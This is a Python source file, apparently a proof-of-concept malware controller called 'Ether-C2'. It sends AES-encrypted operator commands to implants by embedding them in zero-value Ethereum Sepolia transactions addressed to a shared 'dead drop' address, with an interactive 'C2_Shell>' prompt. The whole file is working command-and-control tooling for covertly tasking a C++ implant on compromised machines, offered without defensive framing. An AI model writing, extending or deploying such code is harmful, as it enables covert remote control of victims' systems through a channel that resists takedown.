"""
Project: Ether-C2 (Controller)
Author: LDaw7
Description: Broadcasts Encrypted C2 Commands to Ethereum Sepolia Testnet via 'Dead Drop' transactions.
"""

import os
import json
import time
from web3 import Web3
from eth_account import Account
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

# --- CONFIGURATION ---
# 1. Get a free API key from Infura.io or Alchemy.com
RPC_URL = "https://sepolia.infura.io/v3/YOUR_INFURA_API_KEY"
# 2. Your Controller Wallet (Burner Wallet)
PRIVATE_KEY = "YOUR_PRIVATE_KEY_HERE_DO_NOT_SHARE"
# 3. The "Dead Drop" Address (The shared mailbox)
DEAD_DROP_ADDR = "0x000000000000000000000000000000000000dEaD"
# 4. Shared AES Key (Must match the C++ Implant)
AES_KEY = b"this_is_a_32_byte_secret_key!!!!" # 32 bytes for AES-256

def encrypt_command(cmd: str) -> str:
    """Encrypts command using AES-256-CBC."""
    iv = os.urandom(16) # Random IV for every command
    cipher = AES.new(AES_KEY, AES.MODE_CBC, iv)
    encrypted = cipher.encrypt(pad(cmd.encode(), AES.block_size))
    # Return as hex: IV + EncryptedPayload
    return (iv + encrypted).hex()

def send_command(w3, cmd):
    account = Account.from_key(PRIVATE_KEY)
    
    # 1. Encrypt
    payload_hex = encrypt_command(cmd)
    print(f"[+] Encrypted Payload: {payload_hex}")
    
    # 2. Build Transaction (0 ETH, but with Data)
    tx = {
        'to': DEAD_DROP_ADDR,
        'value': 0,
        'gas': 200000,
        'gasPrice': w3.to_wei('10', 'gwei'),
        'nonce': w3.eth.get_transaction_count(account.address),
        'data': '0x' + payload_hex  # <--- The Payload lives here
    }
    
    # 3. Sign & Send
    signed_tx = w3.eth.account.sign_transaction(tx, PRIVATE_KEY)
    tx_hash = w3.eth.send_raw_transaction(signed_tx.rawTransaction)
    
    print(f"[+] Command Broadcasted! Hash: {w3.to_hex(tx_hash)}")
    print(f"[>] Waiting for block confirmation...")
    w3.eth.wait_for_transaction_receipt(tx_hash)
    print("[*] Command Confirmed on Blockchain.")

def main():
    w3 = Web3(Web3.HTTPProvider(RPC_URL))
    if not w3.is_connected():
        print("[-] Connection to Blockchain Failed.")
        return

    print(f"[*] Connected to Sepolia. Controller: {Account.from_key(PRIVATE_KEY).address}")
    
    while True:
        cmd = input("C2_Shell> ")
        if cmd == "exit": break
        send_command(w3, cmd)

if __name__ == "__main__":
    main()